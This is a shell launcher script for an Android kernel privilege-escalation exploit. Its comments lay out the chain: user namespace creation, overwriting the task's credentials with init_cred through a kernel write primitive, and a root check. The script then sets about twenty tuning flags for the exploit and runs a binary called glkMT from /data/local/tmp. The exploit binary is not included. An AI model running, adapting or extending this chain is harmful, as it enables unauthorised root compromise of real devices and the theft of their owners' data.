#!/system/bin/sh
# Round 104: the smallest chain that can prove L5.
#   unshare(CLONE_NEWUSER)      -> per-pid uid_root bit lit through the HVC
#   task->cred = &init_cred     -> ONE value-arm write (proven to land)
#   getuid()                    -> read-only verify
#   GLK_L5_PARK                 -> exploit parks; no fork, no cred copy, no pid0
# GLK_GHOST_DISARM clears the post-race dangling waiter before anything schedules.
export GLK_L5=1
export GLK_HKIP_UNSHARE=1
export GLK_NO_PID0=1
export GLK_L5_PARK=1
export GLK_GHOST_DISARM=1
export GLK_SIGKICK=1
export GLK_SIGGUARD=1
export GLK_NO_PUNCH=1
export GLK_SHIFT=4
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_NO_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 300 ./glkMT --load-prebuilt-profile ./profile.bin > /data/local/tmp/l5_r114.log 2>&1
echo "rc=$?" > /data/local/tmp/l5_r114.rc
sync
